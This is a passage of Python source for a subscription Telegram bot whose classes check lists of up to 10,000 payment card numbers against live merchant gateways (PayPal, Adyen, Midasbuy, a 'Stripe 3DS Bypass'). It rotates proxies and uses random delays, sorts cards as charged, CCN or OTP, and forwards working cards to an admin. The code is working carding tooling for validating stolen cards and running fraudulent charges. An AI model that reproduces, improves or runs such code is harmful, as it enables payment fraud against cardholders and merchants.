                 logging.error(f"Failed to notify user {self.user_id} about card processing error: {e_send}")
        return not self.is_stopped()
    def run(self, cards_list):
        try:
            self.stats['total'] = len(cards_list)
            self.is_single_card = (self.stats['total'] == 1)
            self.is_first_card = True
            if self.stats['total'] == 0:
                try:
                    self.bot_instance.send_message(self.user_id, "No valid cards found to process.")
                except Exception as e_send: 
                    logging.warning(f"Failed to send 'no valid cards' message to {self.user_id}: {e_send}")
                self.stop()
                return
            max_cards = 10000
            if self.stats['total'] > max_cards:
                try:
                    if hasattr(self.message_context, 'reply_to'):
                        self.message_context.reply_to(f"⚠️ You provided {len(cards_list)} cards. Only the first {max_cards} will be processed.")
                    else:
                        self.bot_instance.send_message(self.user_id, f"⚠️ You provided {len(cards_list)} cards. Only the first {max_cards} will be processed.")
                except Exception as e_send: 
                    logging.warning(f"Failed to send 'too many cards' message to {self.user_id}: {e_send}")
                cards_list = cards_list[:max_cards]
                self.stats['total'] = len(cards_list)
                self.is_single_card = (self.stats['total'] == 1)
            if not self.is_single_card:
                self.update_status()
                self.update_processing_message("Starting...")
            if self.is_single_card:
                self.process_card(cards_list[0])
            else:
                import concurrent.futures
                from concurrent.futures import ThreadPoolExecutor
                executor = ThreadPoolExecutor(max_workers=2)
                try:
                    futures = []
                    for cc in cards_list:
                        if self.is_stopped(): break
                        futures.append(executor.submit(self.process_card, cc))
                    for future in concurrent.futures.as_completed(futures):
                        if self.is_stopped():
                            break
                        try:
                            future.result()
                        except:
                            pass
                finally:
                    executor.shutdown(wait=False, cancel_futures=True)
            send_approved_summary_file(
                self.bot_instance, self.user_id, "Montana 1$ (PayPal)",
                self.approved_cards, force=False
            )                        
            if not self.is_stopped():
                try:
                    self.bot_instance.send_message(self.user_id, "<b>Scanning complete! All cards have been processed.</b>")
                except Exception as e_send:
                    logging.warning(f"Failed to send scan complete message to {self.user_id}: {e_send}")
        except Exception as e:
            logging.error(f"Error in Montana .run for user {self.user_id}: {e}")
            try:
                self.bot_instance.send_message(self.user_id, "❌ An error occurred while processing your request.")
            except Exception as e_send:
                 logging.error(f"Failed to notify user {self.user_id} about run error: {e_send}")
        finally:
            global active_checkers
            unregister_checker(self.user_id, self)

class CharityCardChecker:
    def __init__(self, bot_instance, user_id, message_context):
        self.bot_instance = bot_instance
        self.user_id = user_id
        self.message_context = message_context
        self._stop_event = threading.Event()
        self.stats = {
            'charge': 0, 'insufficient': 0, 'ccn': 0, 'expired': 0,
            'otp': 0, 'declined': 0, 'total': 0, 'processed': 0
        }
        self.status_message_id = None
        self.processing_message_id = None
        self.thread = None
        self.end_time = None
        self.is_single_card = False
        self.is_first_card = True
        self.proxies = get_gateway_proxies(user_id, 'mejor_charge')
        self.approved_cards = []
    def stop(self):
        self._stop_event.set()
        self.end_time = time.time()
    def is_stopped(self):
        return self._stop_event.is_set()
    def update_status(self):
        pass
    def update_processing_message(self, cc):
        mes = types.InlineKeyboardMarkup(row_width=1)
        cm1 = types.InlineKeyboardButton(f"• {cc} •", callback_data='_u8_ignore', style="primary")
        cm2 = types.InlineKeyboardButton(f"𝐂𝐇𝐀𝐑𝐆𝐄𝐃 : [ {self.stats['charge']} ]", callback_data='_x_ignore_charge', style="success", icon_custom_emoji_id="5472030678633684592")
        cm3 = types.InlineKeyboardButton(f"𝐈𝐍𝐒𝐔𝐅𝐅𝐈𝐂𝐈𝐄𝐍𝐓 : [ {self.stats['insufficient']} ]", callback_data='_x_ignore_insuf', style="success", icon_custom_emoji_id="5888604607554262373")
        cm4 = types.InlineKeyboardButton(f"CCN : [ {self.stats['ccn']} ]", callback_data='_x_ignore_ccn', style="success", icon_custom_emoji_id="5472250091332993630")
        cm5 = types.InlineKeyboardButton(f"𝐄𝐗𝐏𝐈𝐑𝐄𝐃 : [ {self.stats['expired']} ]", callback_data='_x_ignore_exp', style="danger", icon_custom_emoji_id="5042112436648281096")
        cm6 = types.InlineKeyboardButton(f"OTP : [ {self.stats['otp']} ]", callback_data='_x_ignore_otp', style="success", icon_custom_emoji_id="6267039884016358504")
        cm7 = types.InlineKeyboardButton(f"𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃 : [ {self.stats['declined']} ]", callback_data='_x_ignore_dead', style="danger", icon_custom_emoji_id="5042112436648281096")
        cm8 = types.InlineKeyboardButton(f"Remaining: [ {self.stats['total'] - self.stats['processed']} ]", callback_data='_x_ignore_rem', style="primary", icon_custom_emoji_id="5382194935057372936")
        cm9 = types.InlineKeyboardButton("Stop", callback_data=f'stop_{self.user_id}', style="danger", icon_custom_emoji_id="6084515769780013003")
        mes.add(cm1, cm2, cm3, cm4, cm5, cm6, cm7, cm8, cm9)
        text_content = premium_emoji("⏳ <b>Wait for processing...</b>\n\n👑 <b>By:</b> @WTF_Ughh\n⚙️ <b>Gateway:</b> mejor CHARGE 5$ ⚡")
        try:
            if not self.processing_message_id:
                msg = self.bot_instance.send_message(self.user_id, text_content, reply_markup=mes, parse_mode='HTML')
                self.processing_message_id = msg.message_id
            else:
                self.bot_instance.edit_message_text(chat_id=self.user_id, message_id=self.processing_message_id, text=text_content, reply_markup=mes)
        except Exception as e:
            logging.warning(f"Failed to update processing message for user {self.user_id}: {e}")
            self.processing_message_id = None
    def process_card(self, cc):
        if self.is_stopped(): return
        expiry_time = get_subscription(self.user_id)
        if not expiry_time:
            try:
                self.bot_instance.send_message(self.user_id, "Your mejor subscription has ended. Stopping scan.")
            except Exception as e_send:
                logging.warning(f"Failed to send subscription message to {self.user_id}: {e_send}")
            self.stop()
            return False
        try:
            if self.is_first_card:
                logging.info(f"First card for user {self.user_id}, adding extra delay...")
                time.sleep(random.uniform(1, 2))
                self.is_first_card = False
            expiry_dt = datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S.%f') if '.' in expiry_time else datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S')
            if datetime.now() >= expiry_dt:
                try:
                    self.bot_instance.send_message(self.user_id, "Your subscription expired during the scan. Stopping.")
                except Exception as e_send:
                     logging.warning(f"Failed to send subscription expired during scan message to {self.user_id}: {e_send}")
                remove_subscription(self.user_id)
                self.stop()
                return False
            proxy_to_use = random.choice(self.proxies) if self.proxies else ""
            try:
                charity_result_dict = mejorCharge1(cc, proxy_str=proxy_to_use)
            except TypeError:
                charity_result_dict = mejorCharge1(cc)
            errors_logger.info(f"User {self.user_id} paid check for {cc}... Raw mejorCharge1 result: {json.dumps(charity_result_dict, ensure_ascii=False)}")
            gateway_card_info = charity_result_dict.get('card_info', {})
            bank = gateway_card_info.get('bank_name', "Unknown Bank")
            scheme = gateway_card_info.get('scheme', "Unknown")
            card_type = gateway_card_info.get('type', "Unknown")
            country = gateway_card_info.get('country_full_name', "Unknown Country")
            emoji = gateway_card_info.get('country_flag', "🌍")
            level = gateway_card_info.get('level', "Unknown")
            bin_format = gateway_card_info.get('bin_format', f"{cc[:6]} - {scheme} - {card_type}")
            proxy_ip = charity_result_dict.get('proxy_ip', 'Device IP')
            formatted_ip = format_ip_display(proxy_ip)
            if bank == "Unknown Bank" or scheme == "Unknown" or card_type == "Unknown":
                bin_info_fallback = get_bin_info(cc[:6])
                bank = bin_info_fallback['bank'] if bank == "Unknown Bank" else bank
                scheme = bin_info_fallback['scheme'] if scheme == "Unknown" else scheme
                card_type = bin_info_fallback['type'] if card_type == "Unknown" else card_type
                country = bin_info_fallback['country'] if country == "Unknown Country" else country
                emoji = bin_info_fallback['emoji'] if emoji == "🌍" else emoji
            self.stats['processed'] += 1
            self.update_status()
            gateway_status = charity_result_dict.get('status', 'declined')
            result_type_from_gateway = charity_result_dict.get('result_type', '')
            result_type_for_admin = None
            is_important_result = False
            if gateway_status == 'approved':
                self.approved_cards.append(cc)
                if result_type_from_gateway == "CHARGE":
                    msg_result = "#CHARGE"
                    status_emoji = "𝐂𝐇𝐀𝐑𝐆𝐄𝐃 💸🔥"
                    self.stats['charge'] += 1
                    result_type_for_admin = "CHARGE"
                    is_important_result = True
                elif result_type_from_gateway == "INSUFFICIENT_FUNDS":
                    msg_result = "#INSUFFICIENT_FUNDS"
                    status_emoji = "𝐈𝐍𝐒𝐔𝐅𝐅𝐈𝐂𝐈𝐄𝐍𝐓 𝐅𝐔𝐍𝐃𝐒 ✅"
                    self.stats['insufficient'] += 1
                    result_type_for_admin = "INSUFFICIENT_FUNDS"
                    is_important_result = True
                elif result_type_from_gateway == "CCN":
                    msg_result = "#CCN"
                    status_emoji = "𝗖𝗖𝗡 ✅"
                    self.stats['ccn'] += 1
                    result_type_for_admin = "CCN"
                    is_important_result = True
                elif result_type_from_gateway == "EXPIRED":
                    msg_result = "#EXPIRED"
                    status_emoji = "𝐄𝐗𝐏𝐈𝐑𝐄𝐃 ✅s"
                    self.stats['expired'] += 1
                    result_type_for_admin = "EXPIRED"
                    is_important_result = True
                elif result_type_from_gateway == "OTP":
                    msg_result = "#OTP"
                    status_emoji = "𝐎𝐓𝐏 𝐑𝐄𝐐𝐔𝐈𝐑𝐄𝐃 🔑"
                    self.stats['otp'] += 1
                    result_type_for_admin = "OTP"
                    is_important_result = True
                else:
                    msg_result = "#Declined"
                    status_emoji = "𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃 ❌"
                    self.stats['declined'] += 1
                    is_important_result = False if not self.is_single_card else True
            else:
                msg_result = "#Declined"
                status_emoji = "𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃 ❌"
                self.stats['declined'] += 1
                is_important_result = False if not self.is_single_card else True
            send_to_user = False
            if self.is_single_card:
                send_to_user = True
            elif is_important_result:
                send_to_user = True
            if send_to_user:
                user_username = self.message_context.from_user.username
                user_display = f"@{user_username}" if user_username else f"User ID: {self.user_id}"
                sections = [
                    ("💳 CARD", cc),
                    ("✨ STATUS", status_emoji),
                    ("📝 RESULT", msg_result),
                    ("⚙️ GATEWAY", "Mejor CHARGE 5$ [PAID]"),
                    ("🌐 PROXY", f"{formatted_ip} [LIVE]"),
                    ("SEPARATOR", ""),
                    ("📊 BIN", bin_format),
                    ("🌍 COUNTRY", f"{country} - {emoji}"),
                    ("🏦 BANK", bank),
                    ("SEPARATOR", ""),
                    ("🤵 BY", user_display)
                ]
                msg_content = format_bot_message("💳 CARD CHECK RESULT", sections)
                try:
                    self.bot_instance.send_message(self.user_id, msg_content, parse_mode='HTML')
                    logging.info(f"Sent result to user {self.user_id}: {msg_result}")
                except Exception as e_send:
                    logging.error(f"Failed to send result message to {self.user_id}: {e_send}")
            if gateway_status == 'approved' and result_type_for_admin in ["CHARGE", "INSUFFICIENT_FUNDS", "CCN", "OTP", "EXPIRED"]:
                send_to_admin_charge(cc, result_type_for_admin, bank, scheme, card_type, country, emoji, "mejor CHARGE 5$ [Paid]", self.user_id, self.message_context.from_user.username or "N/A", level)
            if not self.is_single_card:
                self.update_processing_message(cc)
            delay_time = random.randint(0, 1)
            self._stop_event.wait(delay_time)
        except Exception as e:
            logging.error(f"Error processing card {cc} for user {self.user_id}: {e}")
            try:
                self.bot_instance.send_message(self.user_id, f"❌ حدث خطأ أثناء فحص البطاقة: {cc}")
            except Exception as e_send:
                 logging.error(f"Failed to notify user {self.user_id} about card processing error: {e_send}")
        return not self.is_stopped()
    def run(self, cards_list):
        try:
            self.stats['total'] = len(cards_list)
            self.is_single_card = (self.stats['total'] == 1)
            self.is_first_card = True
            if self.stats['total'] == 0:
                try:
                    self.bot_instance.send_message(self.user_id, "No valid cards found to process.")
                except Exception as e_send: 
                    logging.warning(f"Failed to send 'no valid cards' message to {self.user_id}: {e_send}")
                self.stop()
                return
            max_cards = 100
            if self.stats['total'] > max_cards:
                try:
                    if hasattr(self.message_context, 'reply_to'):
                        self.message_context.reply_to(f"⚠️ You provided {len(cards_list)} cards. Only the first {max_cards} will be processed.")
                    else:
                        self.bot_instance.send_message(self.user_id, f"⚠️ You provided {len(cards_list)} cards. Only the first {max_cards} will be processed.")
                except Exception as e_send: 
                    logging.warning(f"Failed to send 'too many cards' message to {self.user_id}: {e_send}")
                cards_list = cards_list[:max_cards]
                self.stats['total'] = len(cards_list)
                self.is_single_card = (self.stats['total'] == 1)
            if not self.is_single_card:
                self.update_status()
                self.update_processing_message("Starting...")
            for cc in cards_list:
                if self.is_stopped():
                    try:
                        self.bot_instance.send_message(self.user_id, "Scan stopped.")
                    except Exception as e_send: 
                        logging.warning(f"Failed to send 'scan stopped' message to {self.user_id}: {e_send}")
                    break
                if not self.process_card(cc):
                    break
            send_approved_summary_file(
                self.bot_instance, self.user_id, "mejor CHARGE 5$",
                self.approved_cards, force=False
            )
            if not self.is_stopped():
                try:
                    self.bot_instance.send_message(self.user_id, "<b>Scanning complete! All cards have been processed.</b>")
                except Exception as e_send:
                    logging.warning(f"Failed to send scan complete message to {self.user_id}: {e_send}")
        except Exception as e:
            logging.error(f"Error in CharityCardChecker.run for user {self.user_id}: {e}")
            try:
                self.bot_instance.send_message(self.user_id, "❌ An error occurred while processing your request.")
            except Exception as e_send:
                 logging.error(f"Failed to notify user {self.user_id} about run error: {e_send}")
        finally:
            unregister_checker(self.user_id, self)
class AdyenChecker(BraintreeChecker):
    def __init__(self, bot_instance, user_id, message_context):
        super().__init__(bot_instance, user_id, message_context)
        # ← بروكسيات المستخدم
        self.proxies = get_gateway_proxies(user_id, 'adyen')
        self.stats.update({'charge': 0, 'insufficient': 0})
        self.gateway_label = 'Adyen 13$'
    def process_card(self, cc):
        if self.is_stopped(): return
        expiry_time = get_subscription(self.user_id)
        if not expiry_time:
            self.stop()
            return False
        try:
            charge_result_dict = {'status': 'error', 'message': 'Connection Failed'}
            proxy = random.choice(self.proxies) if self.proxies else ""
            charge_result_dict = mejoradyen(cc, proxy=proxy)
            errors_logger.info(f"User {self.user_id} adyen check for {cc}... Result: {json.dumps(charge_result_dict)}")
            gateway_card_info = charge_result_dict.get('card_info', {})
            bank = gateway_card_info.get('bank_name', "Unknown Bank")
            scheme = gateway_card_info.get('scheme', "Unknown")
            card_type = gateway_card_info.get('type', "Unknown")
            country = gateway_card_info.get('country_full_name', "Unknown Country")
            emoji = gateway_card_info.get('country_flag', "🌍")
            level = gateway_card_info.get('level', "Unknown")
            bin_format = gateway_card_info.get('bin_format', f"{cc[:6]} - {scheme} - {card_type}")
            if bank == "Unknown Bank":
                bin_info_fallback = get_bin_info(cc[:6])
                bank, scheme, card_type, country, emoji = bin_info_fallback['bank'], bin_info_fallback['scheme'], bin_info_fallback['type'], bin_info_fallback['country'], bin_info_fallback['emoji']
            self.stats['processed'] += 1
            self.update_status()
            gateway_status = charge_result_dict.get('status', 'declined')
            gateway_message = charge_result_dict.get('message', '').lower()
            result_type = charge_result_dict.get('result_type', '')
            self.current_result = charge_result_dict.get('message', 'Unknown')
            if gateway_status == 'approved':
                self.approved_cards.append(cc)
                if result_type == "CHARGE":
                    msg_result, status_emoji = "#CHARGE", "𝐂𝐇𝐀𝐑𝐆𝐄𝐃 💸 🔥"
                    self.stats['charge'] += 1
                elif result_type == "INSUFFICIENT_FUNDS":
                    msg_result, status_emoji = "#INSUFFICIENT_FUNDS", "𝐈𝐍𝐒𝐔𝐅𝐅𝐈𝐂𝐈𝐄𝐍𝐓 𝐅𝐔𝐍𝐃𝐒  ✅🔥"
                    self.stats['insufficient'] += 1
                elif result_type == "OTP":
                    msg_result, status_emoji = "#3D_SECURE", "𝐀𝐩𝐩𝐫𝐨𝐯𝐞𝐝 𝐎𝐓𝐏✅"
                    self.stats['cvv'] += 1
                else:
                    msg_result, status_emoji = "#CVV", "𝐂𝐕𝐕 ✅"
                    self.stats['cvv'] += 1
                is_important = True
            else:
                msg_result, status_emoji = f"#Declined - {charge_result_dict.get('message', 'Declined')}", "𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃  ❌"
                self.stats['declined'] += 1
                is_important = False
            if self.is_single_card or is_important:
                user_display = f"@{self.message_context.from_user.username}" if self.message_context.from_user.username else f"User ID: {self.user_id}"
                proxy_used = charge_result_dict.get('proxy_ip', 'Direct')
                sections = [("💳 CARD", cc), ("✨ STATUS", status_emoji), ("📝 RESULT", msg_result), ("⚙️ GATEWAY", "Adyen Picsart 🔥"), ("🌐 PROXY", f"{format_ip_display(proxy_used)}"), ("SEPARATOR", ""), ("📊 BIN", bin_format), ("🌍 COUNTRY", f"{country} - {emoji}"), ("🏦 BANK", bank), ("SEPARATOR", ""), ("🤵 BY", user_display)]
                self.bot_instance.send_message(self.user_id, format_bot_message("💳 CARD CHECK RESULT", sections), parse_mode='HTML')
            if not self.is_single_card: self.update_processing_message(cc)
            self._stop_event.wait(random.randint(2, 5))
        except Exception as e:
            logging.error(f"Adyen error: {e}")
        return True
    def update_processing_message(self, cc):
        mes = types.InlineKeyboardMarkup(row_width=1)
        cm1 = types.InlineKeyboardButton(f"• {cc} | {self.current_result[:30]} •", callback_data='_u8_ignore', style="primary")
        cm2 = types.InlineKeyboardButton(f"Approved : [ {self.stats['cvv']} ]", callback_data='_x_ignore_cvv', style="success", icon_custom_emoji_id="5888604607554262373")
        cm3 = types.InlineKeyboardButton(f"Charged : [ {self.stats.get('charge', 0)} ]", callback_data='_x_ignore_charge', style="success", icon_custom_emoji_id="6172325362534451286")
        cm4 = types.InlineKeyboardButton(f"Declined : [ {self.stats['declined']} ]", callback_data='_x_ignore_dead', style="danger", icon_custom_emoji_id="5042112436648281096")
        cm5 = types.InlineKeyboardButton(f"Remaining : [ {self.stats['total'] - self.stats['processed']} ]", callback_data='_x_ignore_rem', style="primary", icon_custom_emoji_id="5382194935057372936")
        cm6 = types.InlineKeyboardButton("Stop", callback_data=f'stop_{self.user_id}', style="danger", icon_custom_emoji_id="6084515769780013003")
        mes.add(cm1, cm2, cm3, cm4, cm5, cm6)
        text_content = "⏳ <b>Processing your cards...</b>\n\n👤 <b>By:</b> @WTF_Ughh\n⚙️ <b>Gateway:</b> Adyen Picsart"
        try:
            if not self.processing_message_id:
                msg = self.bot_instance.send_message(self.user_id, text_content, reply_markup=mes, parse_mode='HTML')
                self.processing_message_id = msg.message_id
            else:
                self.bot_instance.edit_message_text(chat_id=self.user_id, message_id=self.processing_message_id, text=text_content, reply_markup=mes, parse_mode='HTML')
        except Exception as e:
            logging.warning(f"Failed to update processing message for user {self.user_id}: {e}")

class MidasChecker(BraintreeChecker):
    def __init__(self, bot_instance, user_id, message_context, account_override=None):
        super().__init__(bot_instance, user_id, message_context)
        self.proxies = get_gateway_proxies(user_id, 'midasbuy')
        self.gateway_label = 'Midasbuy PUBG'
        self.account_override = account_override
        self.stats.update({'charge': 0, 'insufficient': 0})

    def process_card(self, cc):
        if self.is_stopped():
            return False
        expiry_time = get_subscription(self.user_id)
        if not expiry_time:
            self.stop(); return False
        try:
            mode = get_user_midas_mode(self.user_id)
            player = None
            if mode == "txt":
                from gates.midas.pubg import get_next_player_txt, load_players_txt
                if not load_players_txt():
                    self.bot_instance.send_message(
                        self.user_id,
                        premium_emoji("❌ <b>player.txt فاضي أو غير موجود</b>\n\n"
                                      "ضيف IDs أو غيّر للـSingle من /mdset"),
                        parse_mode='HTML')
                    self.stop(); return False
                base = get_user_midas_player(self.user_id) or {}
                player = get_next_player_txt(
                    user_region=base.get("region", "eg"),
                    user_currency=base.get("currency", ""),
                    user_product=base.get("product"))
                if player:
                    player.setdefault("username", "Player")
                    logging.info(
                        f"[MidasChecker] {cc[:6]}*** → player "
                        f"{player['openid']}|{player['zoneid']} "
                        f"(mode=txt)")
            if not player:
                player = get_user_midas_player(self.user_id)
                if player:
                    logging.info(
                        f"[MidasChecker] {cc[:6]}*** → player "
                        f"{player['openid']}|{player['zoneid']} (mode=single)")
            if not player:
                self.bot_instance.send_message(
                    self.user_id,
                    premium_emoji("❌ <b>Midasbuy player not configured</b>\n\n"
                                  "Send: <code>/mdset</code>"),
                    parse_mode='HTML')
                self.stop(); return False

            # Priority: inline /md override > /mdacc pin > auto-rotate
            pinned = self.account_override or get_user_midas_account(self.user_id)
            proxy = random.choice(self.proxies) if self.proxies else None
            result = midas_check(cc, player, proxy_str=proxy,
                                  account_str=pinned)

            errors_logger.info(
                f"[Midas] user={self.user_id} {cc} -> "
                f"{json.dumps(result, ensure_ascii=False, default=str)}")

            # ── CHARGE → claim the account used ──
            if result.get("result_type") == "CHARGE":
                used = result.get("used_account")
                if used:
                    try:
                        claim_midas_account(self.user_id, used, "CHARGE")
                        masked = used.split(":", 1)[0]
                        self.bot_instance.send_message(
                            self.user_id,
                            premium_emoji(
                                f"🎉 <b>CHARGE!</b>\n\n"
                                f"💳 <code>{cc}</code>\n"
                                f"🔑 <b>Account:</b> <code>{masked}</code>\n\n"
                                f"<i>Claimed &amp; pinned to you — removed from midas.txt.</i>"
                            ),
                            parse_mode='HTML'
                        )
                    except Exception as e_claim:
                        logging.error(f"[mdacc] claim failed: {e_claim}")

            # ── auto-discover + cache player name (once) ──
            discovered = result.get("player_name") or ""
            if discovered and not player.get("username"):
                try:
                    set_user_midas_player(
                        self.user_id, player["openid"], player["zoneid"],
                        player["region"], player.get("currency") or "",
                        username=discovered)
                    try:
                        self.bot_instance.send_message(
                            self.user_id,
                            premium_emoji(
                                f"🎮 <b>Player detected:</b> "
                                f"<code>{discovered}</code>\n"
                                f"<i>saved — next run will show name instead of ID</i>"
                            ),
                            parse_mode='HTML')
                    except Exception:
                        pass
                except Exception:
                    pass

            ci = result.get('card_info', {})
            bank = ci.get('bank_name', 'Unknown Bank')
            scheme = ci.get('scheme', 'Unknown')
            card_type = ci.get('type', 'Unknown')
            country = ci.get('country_full_name', 'Unknown Country')
            emoji = ci.get('country_flag', '🌍')
            level = ci.get('level', 'Unknown')
            bin_format = ci.get('bin_format', f"{cc[:6]} - {scheme} - {card_type}")
            proxy_ip = result.get('proxy_ip', 'Direct')

            self.stats['processed'] += 1
            rt = result.get('result_type', '')
            gateway_status = result.get('status', 'declined')
            gateway_message = result.get('message', '')
            self.current_result = gateway_message or gateway_status

            result_type_for_admin = None
            is_important = False

            if gateway_status == 'approved':
                self.approved_cards.append(cc)
                if rt == 'CHARGE':
                    msg_result = "#CHARGE"; status_emoji = "𝐂𝐇𝐀𝐑𝐆𝐄𝐃 💸🔥"
                    self.stats['charge'] += 1
                    result_type_for_admin = "CHARGE"; is_important = True
                elif rt == 'INSUFFICIENT_FUNDS':
                    msg_result = "#INSUFFICIENT_FUNDS"; status_emoji = "𝐈𝐍𝐒𝐔𝐅𝐅𝐈𝐂𝐈𝐄𝐍𝐓 𝐅𝐔𝐍𝐃𝐒 ✅"
                    self.stats['insufficient'] += 1
                    result_type_for_admin = "INSUFFICIENT_FUNDS"; is_important = True
                elif rt == 'CCN':
                    msg_result = "#CCN"; status_emoji = "𝐂𝐂𝐍 ✅"
                    result_type_for_admin = "CCN"; is_important = True
                elif rt == 'OTP':
                    msg_result = "#OTP"; status_emoji = "𝐎𝐓𝐏 𝐑𝐄𝐐𝐔𝐈𝐑𝐄𝐃 🔐"
                    self.stats['cvv'] += 1
                    result_type_for_admin = "OTP"; is_important = True
                elif rt == 'EXPIRED':
                    msg_result = "#EXPIRED"; status_emoji = "𝐄𝐗𝐏𝐈𝐑𝐄𝐃 ✅"
                    result_type_for_admin = "EXPIRED"; is_important = True
                else:
                    msg_result = "#CVV"; status_emoji = "𝐂𝐕𝐕 ✅"
                    result_type_for_admin = "CVV"; is_important = True
            else:
                msg_result = "#Declined"; status_emoji = "𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃 ❌"
                self.stats['declined'] += 1
                if gateway_message and self.is_single_card:
                    msg_result = f"#Declined - {gateway_message[:50]}"

            if self.is_single_card or is_important:
                uname = getattr(self.message_context.from_user, 'username', None)
                user_display = f"@{uname}" if uname else f"User ID: {self.user_id}"
                sections = [
                    ("💳 CARD", cc), ("✨ STATUS", status_emoji),
                    ("📝 RESULT", msg_result),
                    ("⚙️ GATEWAY", "Midasbuy PUBG 🎮"),
                    ("🌐 PROXY", f"{format_ip_display(proxy_ip)} [LIVE]"),
                    ("SEPARATOR", ""),
                    ("📊 BIN", bin_format),
                    ("🌍 COUNTRY", f"{country} - {emoji}"),
                    ("🏦 BANK", bank), ("SEPARATOR", ""),
                    ("🤵 BY", user_display),
                ]
                try:
                    self.bot_instance.send_message(
                        self.user_id,
                        format_bot_message("💳 CARD CHECK RESULT", sections),
                        parse_mode='HTML')
                except Exception as e:
                    logging.error(f"[Midas] send failed: {e}")

            if gateway_status == 'approved' and result_type_for_admin in \
                    ["CHARGE", "INSUFFICIENT_FUNDS", "CCN", "OTP", "CVV", "EXPIRED"]:
                send_to_admin_charge(
                    cc, result_type_for_admin, bank, scheme, card_type,
                    country, emoji, "Midasbuy PUBG 🎮", self.user_id,
                    getattr(self.message_context.from_user, 'username', None) or "N/A",
                    level)

            if not self.is_single_card:
                self.update_processing_message(cc)
            self._stop_event.wait(random.randint(1, 3))
        except Exception as e:
            logging.error(f"[Midas] process_card error for {cc}: {e}")
        return not self.is_stopped()

    def update_processing_message(self, cc):
        mes = types.InlineKeyboardMarkup(row_width=1)
        mes.add(
            types.InlineKeyboardButton(f"• {cc} | {self.current_result[:28]} •",
                                       callback_data='_u8_ignore', style="primary"),
            types.InlineKeyboardButton(f"CHARGED : [ {self.stats.get('charge', 0)} ]",
                                       callback_data='_x_ignore_charge', style="success",
                                       icon_custom_emoji_id="5472030678633684592"),
            types.InlineKeyboardButton(f"INSUFFICIENT : [ {self.stats.get('insufficient', 0)} ]",
                                       callback_data='_x_ignore_insuf', style="success",
                                       icon_custom_emoji_id="5888604607554262373"),
            types.InlineKeyboardButton(f"APPROVED : [ {self.stats['cvv']} ]",
                                       callback_data='_x_ignore_cvv', style="success",
                                       icon_custom_emoji_id="5888604607554262373"),
            types.InlineKeyboardButton(f"DECLINED : [ {self.stats['declined']} ]",
                                       callback_data='_x_ignore_dead', style="danger",
                                       icon_custom_emoji_id="5042112436648281096"),
            types.InlineKeyboardButton(f"Remaining : [ {self.stats['total'] - self.stats['processed']} ]",
                                       callback_data='_x_ignore_rem', style="primary",
                                       icon_custom_emoji_id="5382194935057372936"),
            types.InlineKeyboardButton("Stop", callback_data=f'stop_{self.user_id}',
                                       style="danger",
                                       icon_custom_emoji_id="6084515769780013003"),
        )
        text = premium_emoji("⏳ <b>Wait for processing...</b>\n\n"
                             "👑 <b>By:</b> @WTF_Ughh\n"
                             "⚙️ <b>Gateway:</b> Midasbuy PUBG 🎮")
        try:
            if not self.processing_message_id:
                msg = self.bot_instance.send_message(
                    self.user_id, text, reply_markup=mes, parse_mode='HTML')
                self.processing_message_id = msg.message_id
            else:
                self.bot_instance.edit_message_text(
                    chat_id=self.user_id, message_id=self.processing_message_id,
                    text=text, reply_markup=mes)
        except Exception as e:
            logging.warning(f"[Midas] update_processing: {e}")
            self.processing_message_id = None

# ═══════════════════════════════════════════════════════════════════════
# Stripe 3DS Bypass — /ss
# ═══════════════════════════════════════════════════════════════════════

class Stripe3DSChecker:
    def __init__(self, bot_instance, user_id, message_context, checkout_url):
        self.bot_instance = bot_instance
        self.user_id = user_id
        self.message_context = message_context
        self._stop_event = threading.Event()
        self.checkout_url = checkout_url
        self.stats = {'charge': 0, 'otp': 0, 'declined': 0, 'error': 0,
                      'total': 0, 'processed': 0}
        self.processing_message_id = None
        self.is_single_card = False
        self.is_first_card = True
        self.current_result = "Starting..."
        self.proxies = get_gateway_proxies(user_id, 'stripe_3ds')
        self.approved_cards = []
        self.otp_cards = []

    def stop(self):
        self._stop_event.set()

    def is_stopped(self):
        return self._stop_event.is_set()

    def update_processing_message(self, cc):
        mes = types.InlineKeyboardMarkup(row_width=1)
        cm1 = types.InlineKeyboardButton(f"• {cc} | {self.current_result[:28]} •",
                                          callback_data='_u8_ignore', style="primary")
        cm2 = types.InlineKeyboardButton(f"CHARGED : [ {self.stats['charge']} ]",
                                          callback_data='_x_ignore_charge', style="success",
                                          icon_custom_emoji_id="5472030678633684592")
        cm3 = types.InlineKeyboardButton(f"OTP : [ {self.stats['otp']} ]",
                                          callback_data='_x_ignore_otp', style="success",
                                          icon_custom_emoji_id="6267039884016358504")
        cm4 = types.InlineKeyboardButton(f"DECLINED : [ {self.stats['declined']} ]",
                                          callback_data='_x_ignore_dead', style="danger",
                                          icon_custom_emoji_id="5042112436648281096")
        cm5 = types.InlineKeyboardButton(f"Remaining: [ {self.stats['total'] - self.stats['processed']} ]",
                                          callback_data='_x_ignore_rem', style="primary",
                                          icon_custom_emoji_id="5382194935057372936")
        cm6 = types.InlineKeyboardButton("Stop", callback_data=f'stop_{self.user_id}',
                                          style="danger",
                                          icon_custom_emoji_id="6084515769780013003")
        mes.add(cm1, cm2, cm3, cm4, cm5, cm6)
        text = premium_emoji(
            "⏳ <b>Wait for processing...</b>\n\n"
            "👑 <b>By:</b> @WTF_Ughh\n"
            "⚙️ <b>Gateway:</b> Stripe 3DS Bypass 🔐"
        )
        try:
            if not self.processing_message_id:
                msg = self.bot_instance.send_message(self.user_id, text,
                                                      reply_markup=mes, parse_mode='HTML')
                self.processing_message_id = msg.message_id
            else:
                self.bot_instance.edit_message_text(chat_id=self.user_id,
                                                     message_id=self.processing_message_id,
                                                     text=text, reply_markup=mes)
        except Exception as e:
            logging.warning(f"[3DS] update_processing failed: {e}")
            self.processing_message_id = None

    def process_card(self, cc):
        if self.is_stopped():
            return False

        expiry_time = get_subscription(self.user_id)
        if not expiry_time:
            self.stop()
            return False

        try:
            if self.is_first_card:
                time.sleep(random.uniform(0, 1))
                self.is_first_card = False

            proxy_to_use = random.choice(self.proxies) if self.proxies else ""
            result = stripe_3ds_check(cc, self.checkout_url, proxy_str=proxy_to_use)

            errors_logger.info(
                f"[Stripe3DS] User {self.user_id} {cc} -> "
                f"{json.dumps(result, ensure_ascii=False)}"
            )

            gateway_card_info = result.get('card_info', {})
